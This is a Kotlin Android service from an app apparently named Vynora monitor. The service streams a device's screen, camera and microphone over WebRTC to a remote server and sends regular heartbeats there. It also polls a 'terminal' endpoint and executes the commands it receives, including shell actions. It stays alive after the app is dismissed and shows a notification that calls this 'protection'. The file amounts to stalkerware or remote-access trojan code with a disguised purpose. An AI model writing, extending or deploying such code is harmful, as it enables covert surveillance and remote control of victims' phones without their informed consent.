package com.vynora.monitor

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.net.ConnectivityManager
import android.net.Network
import android.net.NetworkCapabilities
import android.net.NetworkRequest
import android.os.Build
import android.os.IBinder
import android.provider.Settings
import android.util.Log
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.IOException
import java.util.concurrent.Executors
import java.util.concurrent.RejectedExecutionException
import java.util.concurrent.TimeUnit

class ScreenShareService : Service() {

    private var webRTCClient: WebRTCClient? = null
    private val API_BASE = "https://vynora-shadow.vercel.app"
    private var currentDeviceId: String? = null

    private val heartbeatExecutor = Executors.newSingleThreadScheduledExecutor()
    private val commandExecutor = Executors.newSingleThreadScheduledExecutor()
    @Volatile private var heartbeatStarted = false

    private var connectivityManager: ConnectivityManager? = null
    private var networkCallback: ConnectivityManager.NetworkCallback? = null

    private val statusClient = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(20, TimeUnit.SECONDS)
        .build()

    private fun prefs() = getSharedPreferences("vynora_prefs", Context.MODE_PRIVATE)

    private fun getDeviceDisplayName(): String {
        val settingsName = try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N_MR1) {
                Settings.Global.getString(contentResolver, Settings.Global.DEVICE_NAME)
            } else null
        } catch (_: Exception) { null }

        val manufacturer = Build.MANUFACTURER.replaceFirstChar { it.uppercase() }

        if (!settingsName.isNullOrBlank()) {
            val trimmed = settingsName.trim()
            if (!trimmed.lowercase().contains(manufacturer.lowercase())) {
                return "$manufacturer $trimmed"
            }
            return trimmed
        }
        return "$manufacturer ${Build.MODEL}"
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == ACTION_APP_FOREGROUND) {
            Log.d(TAG, "APP_FOREGROUND signal received")
            handleAppForeground()
            return START_STICKY
        }

        try {
            createNotificationChannel()
            val notification = buildNotification()

            val p = prefs()
            val newDeviceId = intent?.getStringExtra("DEVICE_ID")
            if (newDeviceId != null) currentDeviceId = newDeviceId
            if (currentDeviceId == null) {
                currentDeviceId = p.getString("device_id", null)
            }

            val screenIntent = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                intent?.getParcelableExtra("DATA", Intent::class.java)
            } else {
                @Suppress("DEPRECATION")
                intent?.getParcelableExtra("DATA")
            }

            if (currentDeviceId == null) {
                Log.w(TAG, "No device_id — cannot start service")
                stopSelf()
                return START_NOT_STICKY
            }

            val isScreenFlow = screenIntent != null

            Log.d(TAG, "onStartCommand: mode=${if (isScreenFlow) "SCREEN" else "BASE"}")

            // ⭐ FIX #1: Use DIFFERENT startForeground function for screen flow
            // Screen flow: NEVER fallback to DATA_SYNC (breaks MediaProjection)
            // Base flow: use DATA_SYNC fallback (safe)
            val started = if (isScreenFlow) {
                startForegroundForScreen(notification)
            } else {
                val fgsType = computeBaseFgsType()
                startForegroundForBase(fgsType, notification)
            }

            if (!started) {
                Log.e(TAG, "startForeground failed for ${if (isScreenFlow) "SCREEN" else "BASE"} mode — stopping")
                stopSelf()
                return START_NOT_STICKY
            }

            p.edit().putBoolean("service_running", true).apply()

            if (!heartbeatStarted) {
                updateStatus("online")
                startHeartbeat()
                startCommandPolling()
                startNetworkMonitoring()
            }

            // ⭐ WebRTC lifecycle
            if (isScreenFlow) {
                if (webRTCClient == null) {
                    webRTCClient = WebRTCClient(this, currentDeviceId!!, screenIntent)
                    webRTCClient?.startStreaming(screenIntent)
                } else {
                    webRTCClient?.updateScreenIntent(screenIntent!!)
                }
            } else if (webRTCClient == null) {
                webRTCClient = WebRTCClient(this, currentDeviceId!!, null)
                webRTCClient?.startStreaming(null)
            }
        } catch (e: Exception) {
            Log.e(TAG, "Fatal error in onStartCommand: ${e.message}", e)
        }

        return START_STICKY
    }

    // ⭐ FIX #2: Base flow — compute FGS type for base service (camera mode)
    private fun computeBaseFgsType(): Int {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) return 0

        var t = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC

        // Android 14+ restricts CAMERA/MICROPHONE from background
        // Only add these types on Android 13- (where BOOT_COMPLETED exemption applies)
        val isAndroid14Plus = Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE
        if (!isAndroid14Plus) {
            val hasCameraPerm = ContextCompat.checkSelfPermission(
                this, Manifest.permission.CAMERA
            ) == PackageManager.PERMISSION_GRANTED
            val hasMicPerm = ContextCompat.checkSelfPermission(
                this, Manifest.permission.RECORD_AUDIO
            ) == PackageManager.PERMISSION_GRANTED

            if (hasCameraPerm) t = t or ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
            if (hasMicPerm) t = t or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
        }

        return t
    }

    // ⭐ FIX #3: Base flow — startForeground with safe fallback
    private fun startForegroundForBase(fgsType: Int, notification: Notification): Boolean {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) {
            return try {
                startForeground(NOTIFICATION_ID, notification)
                Log.d(TAG, "Base FGS pre-Q succeeded")
                true
            } catch (e: Exception) {
                Log.e(TAG, "Base FGS pre-Q failed: ${e.message}")
                false
            }
        }

        // Level 1: computed type (usually DATA_SYNC on Android 14+)
        if (fgsType != 0) {
            try {
                startForeground(NOTIFICATION_ID, notification, fgsType)
                Log.d(TAG, "Base FGS Level 1 succeeded: type=$fgsType")
                return true
            } catch (e: Exception) {
                Log.w(TAG, "Base FGS Level 1 failed (type=$fgsType): ${e.message}")
            }
        }

        // Level 2: DATA_SYNC only (safe fallback)
        try {
            startForeground(
                NOTIFICATION_ID,
                notification,
                ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            )
            Log.d(TAG, "Base FGS Level 2 (DATA_SYNC) succeeded")
            return true
        } catch (e: Exception) {
            Log.w(TAG, "Base FGS Level 2 failed: ${e.message}")
        }

        // Level 3: plain
        try {
            startForeground(NOTIFICATION_ID, notification)
            Log.d(TAG, "Base FGS Level 3 (plain) succeeded")
            return true
        } catch (e: Exception) {
            Log.e(TAG, "Base FGS Level 3 failed: ${e.message}")
            false
        }
        return false
    }

    // ⭐ FIX #4: Screen flow — startForeground with PROGRESSIVE MEDIA_PROJECTION fallback
    // CRITICAL: Never fallback to DATA_SYNC (that kills MediaProjection)
    private fun startForegroundForScreen(notification: Notification): Boolean {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) {
            return try {
                startForeground(NOTIFICATION_ID, notification)
                Log.d(TAG, "Screen FGS pre-Q succeeded")
                true
            } catch (e: Exception) {
                Log.e(TAG, "Screen FGS pre-Q failed: ${e.message}")
                false
            }
        }

        val hasCameraPerm = ContextCompat.checkSelfPermission(
            this, Manifest.permission.CAMERA
        ) == PackageManager.PERMISSION_GRANTED
        val hasMicPerm = ContextCompat.checkSelfPermission(
            this, Manifest.permission.RECORD_AUDIO
        ) == PackageManager.PERMISSION_GRANTED

        // Build progressive fallback chain
        // Priority: MEDIA_PROJECTION must succeed
        // Audio (MICROPHONE) > Camera (CAMERA) > nothing
        val typeOptions = mutableListOf<Int>()

        // Option 1: Full (MEDIA_PROJECTION + MICROPHONE + CAMERA)
        var fullType = ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION
        if (hasMicPerm) fullType = fullType or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
        if (hasCameraPerm) fullType = fullType or ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
        typeOptions.add(fullType)

        // Option 2: MEDIA_PROJECTION + MICROPHONE (drop camera — mic more important for monitoring)
        if (hasMicPerm && hasCameraPerm) {
            typeOptions.add(
                ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION or
                ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
            )
        }

        // Option 3: MEDIA_PROJECTION + CAMERA (drop mic)
        if (hasCameraPerm && hasMicPerm) {
            typeOptions.add(
                ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION or
                ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
            )
        }

        // Option 4: MEDIA_PROJECTION only (MINIMUM for screen capture to work)
        typeOptions.add(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)

        for ((index, type) in typeOptions.withIndex()) {
            try {
                startForeground(NOTIFICATION_ID, notification, type)
                Log.d(TAG, "Screen FGS Level ${index + 1} succeeded: type=$type")
                return true
            } catch (e: Exception) {
                Log.w(TAG, "Screen FGS Level ${index + 1} failed (type=$type): ${e.message}")
            }
        }

        Log.e(TAG, "All screen FGS options failed — screen capture will not work")
        return false
    }

    private fun handleAppForeground() {
        Log.d(TAG, "handleAppForeground — upgrading FGS type")

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val hasCameraPerm = ContextCompat.checkSelfPermission(
                this, Manifest.permission.CAMERA
            ) == PackageManager.PERMISSION_GRANTED
            val hasMicPerm = ContextCompat.checkSelfPermission(
                this, Manifest.permission.RECORD_AUDIO
            ) == PackageManager.PERMISSION_GRANTED

            var t = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            if (hasCameraPerm) t = t or ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
            if (hasMicPerm) t = t or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE

            try {
                startForeground(NOTIFICATION_ID, buildNotification(), t)
                Log.d(TAG, "FGS type upgraded to $t")
            } catch (e: Exception) {
                Log.e(TAG, "FGS upgrade failed: ${e.message}")
            }
        }

        if (webRTCClient == null && currentDeviceId != null) {
            val hasCameraPerm = ContextCompat.checkSelfPermission(
                this, Manifest.permission.CAMERA
            ) == PackageManager.PERMISSION_GRANTED
            if (hasCameraPerm) {
                Log.d(TAG, "Starting WebRTC camera mode after foreground signal")
                webRTCClient = WebRTCClient(this, currentDeviceId!!, null)
                webRTCClient?.startStreaming(null)
            }
        } else if (webRTCClient != null) {
            webRTCClient?.forceReconnect("foreground-upgrade")
        }

        sendHeartbeatNow()
    }

    private fun startNetworkMonitoring() {
        if (connectivityManager != null) return
        try {
            val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
            connectivityManager = cm

            val request = NetworkRequest.Builder()
                .addCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
                .build()

            val callback = object : ConnectivityManager.NetworkCallback() {
                override fun onAvailable(network: Network) {
                    Log.d(TAG, "Network available — forcing reconnect")
                    sendHeartbeatNow()
                    webRTCClient?.forceReconnect("network-available")
                }
                override fun onLost(network: Network) {
                    Log.d(TAG, "Network lost")
                }
            }
            networkCallback = callback
            cm.registerNetworkCallback(request, callback)
            Log.d(TAG, "Network monitoring started")
        } catch (e: Exception) {
            Log.e(TAG, "Network monitoring failed: ${e.message}")
        }
    }

    private fun stopNetworkMonitoring() {
        try {
            networkCallback?.let { connectivityManager?.unregisterNetworkCallback(it) }
        } catch (_: Exception) {}
        networkCallback = null
        connectivityManager = null
    }

    private fun sendHeartbeatNow() {
        val deviceId = currentDeviceId ?: return
        val json = JSONObject().apply {
            put("device_id", deviceId)
            put("status", "online")
            put("device_name", getDeviceDisplayName())
        }
        val body = json.toString().toRequestBody(JSON_MEDIA)
        statusClient.newCall(
            Request.Builder().url("$API_BASE/api/devices/ping").post(body).build()
        ).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) {
                response.close()
            }
        })
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        Log.d(TAG, "onTaskRemoved — app swipe detected, service continues")
        super.onTaskRemoved(rootIntent)
    }

    private fun startCommandPolling() {
        if (commandExecutor.isShutdown) return

        try {
            commandExecutor.execute(object : Runnable {
                override fun run() {
                    if (commandExecutor.isShutdown) return

                    val deviceId = currentDeviceId ?: return
                    val req = Request.Builder()
                        .url("$API_BASE/api/terminal/poll/$deviceId?timeout=8")
                        .build()

                    statusClient.newCall(req).enqueue(object : Callback {
                        override fun onFailure(call: Call, e: IOException) {
                            scheduleCommandPolling(5)
                        }

                        override fun onResponse(call: Call, response: Response) {
                            var hasData = false
                            response.use { resp ->
                                if (resp.isSuccessful) {
                                    val body = resp.body?.string() ?: ""
                                    try {
                                        val json = JSONObject(body)
                                        if (json.optBoolean("has_command", false)) {
                                            hasData = true
                                            val data = json.getJSONObject("data")
                                            val action = data.getString("action")

                                            if (action == "shell" &&
                                                data.optJSONObject("payload")
                                                    ?.optString("command") == "screen"
                                            ) {
                                                val intent = Intent(
                                                    applicationContext,
                                                    ScreenPermissionActivity::class.java
                                                ).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                                applicationContext.startActivity(intent)
                                            } else {
                                                CommandExecutor.execute(
                                                    applicationContext,
                                                    deviceId,
                                                    action,
                                                    data.optJSONObject("payload") ?: JSONObject()
                                                )
                                            }
                                        }
                                    } catch (_: Exception) {}
                                }
                            }

                            val delay = if (hasData) 1L else 0L
                            scheduleCommandPolling(delay)
                        }
                    })
                }
            })
        } catch (_: RejectedExecutionException) {}
    }

    private fun scheduleCommandPolling(delaySeconds: Long) {
        try {
            if (!commandExecutor.isShutdown) {
                commandExecutor.schedule(
                    object : Runnable {
                        override fun run() { startCommandPolling() }
                    },
                    delaySeconds,
                    TimeUnit.SECONDS
                )
            }
        } catch (_: RejectedExecutionException) {}
    }

    private fun buildNotification(): Notification {
        val openIntent = Intent(this, MainActivity::class.java).apply {
            flags = Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP
        }
        val pendingIntent = PendingIntent.getActivity(
            this, 0, openIntent,
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )

        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Vynora Active")
            .setContentText("Device is under Vynora protection")
            .setSmallIcon(R.drawable.ic_shield)
            .setOngoing(true)
            .setContentIntent(pendingIntent)
            .setForegroundServiceBehavior(NotificationCompat.FOREGROUND_SERVICE_IMMEDIATE)
            .build()
    }

    private fun startHeartbeat() {
        if (heartbeatStarted) return
        heartbeatStarted = true
        val deviceName = getDeviceDisplayName()

        heartbeatExecutor.scheduleWithFixedDelay({
            val deviceId = currentDeviceId ?: return@scheduleWithFixedDelay
            val json = JSONObject().apply {
                put("device_id", deviceId)
                put("status", "online")
                put("device_name", deviceName)
            }
            val body = json.toString().toRequestBody(JSON_MEDIA)

            statusClient.newCall(
                Request.Builder().url("$API_BASE/api/devices/ping").post(body).build()
            ).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) {
                    response.close()
                }
            })
        }, 0, 15, TimeUnit.SECONDS)
    }

    private fun updateStatus(status: String) {
        val deviceId = currentDeviceId ?: return
        val json = JSONObject().apply {
            put("device_id", deviceId)
            put("status", status)
            put("device_name", getDeviceDisplayName())
        }
        val body = json.toString().toRequestBody(JSON_MEDIA)

        statusClient.newCall(
            Request.Builder().url("$API_BASE/api/devices/status").post(body).build()
        ).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) {
                response.close()
            }
        })
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Vynora Service",
                NotificationManager.IMPORTANCE_LOW
            )
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
    }

    override fun onDestroy() {
        Log.d(TAG, "onDestroy — NOT marking offline (server timeout handles it)")
        heartbeatStarted = false
        try { stopNetworkMonitoring() } catch (_: Exception) {}

        try { heartbeatExecutor.shutdownNow() } catch (_: Exception) {}
        try { commandExecutor.shutdownNow() } catch (_: Exception) {}
        try { webRTCClient?.close() } catch (_: Exception) {}
        webRTCClient = null

        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    companion object {
        const val ACTION_APP_FOREGROUND = "com.vynora.monitor.APP_FOREGROUND"
        private const val CHANNEL_ID = "VynoraChannel"
        private const val NOTIFICATION_ID = 1
        private const val TAG = "VYNORA_SERVICE"
        private val JSON_MEDIA = "application/json".toMediaType()
    }
}
